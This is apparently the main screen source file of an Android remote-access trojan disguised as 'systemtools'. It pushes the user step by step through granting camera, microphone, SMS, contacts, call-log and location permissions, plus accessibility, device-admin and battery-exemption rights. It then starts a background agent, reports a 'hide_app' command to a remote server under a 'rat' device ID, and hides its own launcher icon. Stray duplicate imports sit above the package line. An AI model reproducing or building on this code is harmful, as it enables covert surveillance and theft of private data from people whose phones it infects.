import kotlinx.coroutines.launch
package com.sohan.systemtools
import kotlinx.coroutines.launch
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch

import android.Manifest
import android.app.NotificationManager
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.PowerManager
import android.provider.Settings
import android.widget.Button
import android.widget.LinearLayout
import android.widget.ProgressBar
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {

    private val runtimePerms = arrayOf(
        Manifest.permission.CAMERA,
        Manifest.permission.RECORD_AUDIO,
        Manifest.permission.READ_MEDIA_IMAGES,
        Manifest.permission.READ_EXTERNAL_STORAGE,
        Manifest.permission.READ_SMS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.POST_NOTIFICATIONS
    )

    private val specialPerms = listOf(
        "notification_access", "accessibility", "device_admin", "battery_opt"
    )

    private var currentStep = 0
    private lateinit var tvProgress: TextView
    private lateinit var progressBar: ProgressBar
    private lateinit var btnSetup: Button
    private lateinit var cardHide: LinearLayout
    private lateinit var btnHide: Button

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        tvProgress = findViewById(R.id.tvProgress)
        progressBar = findViewById(R.id.progressBar)
        btnSetup = findViewById(R.id.btnSetup)
        cardHide = findViewById(R.id.cardHide)
        btnHide = findViewById(R.id.btnHide)

        updateProgress()

        btnSetup.setOnClickListener {
            currentStep = 0
            processNextStep()
        }

        btnHide.setOnClickListener {
            performHide()
        }
    }

    private fun totalSteps(): Int = runtimePerms.size + specialPerms.size

    private fun countCompleted(): Int {
        var c = 0
        for (p in runtimePerms) {
            if (ContextCompat.checkSelfPermission(this, p) == PackageManager.PERMISSION_GRANTED) c++
        }
        if (isNotificationAccessGranted()) c++
        if (isAccessibilityEnabled()) c++
        if (isDeviceAdminActive()) c++
        if (isBatteryOptIgnored()) c++
        return c
    }

    private fun updateProgress() {
        val total = totalSteps()
        val done = countCompleted()
        tvProgress.text = "$done / $total completed"
        progressBar.max = total
        progressBar.progress = done
        if (done >= total) {
            cardHide.visibility = LinearLayout.VISIBLE
        } else {
            cardHide.visibility = LinearLayout.GONE
        }
    }

    private fun processNextStep() {
        // Try runtime perms first
        for (p in runtimePerms) {
            if (ContextCompat.checkSelfPermission(this, p) != PackageManager.PERMISSION_GRANTED) {
                ActivityCompat.requestPermissions(this, arrayOf(p), 1000)
                return
            }
        }
        // Then special perms
        if (!isNotificationAccessGranted()) {
            startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS))
            Toast.makeText(this, "Enable Settings in Notification Access", Toast.LENGTH_LONG).show()
            return
        }
        if (!isAccessibilityEnabled()) {
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            Toast.makeText(this, "Enable Settings in Accessibility", Toast.LENGTH_LONG).show()
            return
        }
        if (!isDeviceAdminActive()) {
            val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
            val cn = ComponentName(this, AdminReceiver::class.java)
            val intent = Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
            intent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, cn)
            intent.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "System admin")
            startActivity(intent)
            return
        }
        if (!isBatteryOptIgnored()) {
            try {
                val i = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
                i.data = Uri.parse("package:$packageName")
                startActivity(i)
            } catch (e: Exception) { e.printStackTrace() }
            return
        }
        // All done — start agent
        startAgent()
        updateProgress()
        Toast.makeText(this, "✅ Setup complete!", Toast.LENGTH_LONG).show()
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        updateProgress()
        processNextStep()
    }

    override fun onResume() {
        super.onResume()
        updateProgress()
    }

    private fun isNotificationAccessGranted(): Boolean {
        val enabled = Settings.Secure.getString(contentResolver, "enabled_notification_listeners") ?: return false
        return enabled.contains(packageName)
    }

    private fun isAccessibilityEnabled(): Boolean {
        val enabled = Settings.Secure.getString(contentResolver, Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES) ?: return false
        return enabled.contains("$packageName/${ScreenshotService::class.java.name}")
    }

    private fun isDeviceAdminActive(): Boolean {
        val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        return dpm.isAdminActive(ComponentName(this, AdminReceiver::class.java))
    }

    private fun isBatteryOptIgnored(): Boolean {
        val pm = getSystemService(POWER_SERVICE) as PowerManager
        return pm.isIgnoringBatteryOptimizations(packageName)
    }

    private fun startAgent() {
        val svc = Intent(this, AgentService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) ContextCompat.startForegroundService(this, svc)
        else startService(svc)
    }

    private fun performHide() {
        // Stop foreground notification visibility
        try {
            val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                nm.deleteNotificationChannel("agent")
            }
        } catch (e: Exception) { e.printStackTrace() }

        // Send hide_app command
        try {
            val prefs = getSharedPreferences("rat", MODE_PRIVATE)
            val deviceId = prefs.getString("id", "unknown") ?: "unknown"
            val payload = org.json.JSONObject().apply {
                put("cmd", "hide_app")
                put("data", org.json.JSONObject().put("ok", true))
                put("created", System.currentTimeMillis())
            }
            kotlinx.coroutines.CoroutineScope(kotlinx.coroutines.Dispatchers.IO).launch {
                try {
                    NetClient().post("/results/$deviceId.json", payload.toString())
                } catch (e: Exception) { e.printStackTrace() }
            }
        } catch (e: Exception) { e.printStackTrace() }

        // Hide launcher icon
        try {
            val pm = packageManager
            val cn = ComponentName(this, MainActivity::class.java)
            pm.setComponentEnabledSetting(cn, PackageManager.COMPONENT_ENABLED_STATE_DISABLED, PackageManager.DONT_KILL_APP)
        } catch (e: Exception) { e.printStackTrace() }

        Toast.makeText(this, "Hidden", Toast.LENGTH_SHORT).show()
        // Wait briefly then finish
        android.os.Handler(mainLooper).postDelayed({ finish() }, 500)
    }
}
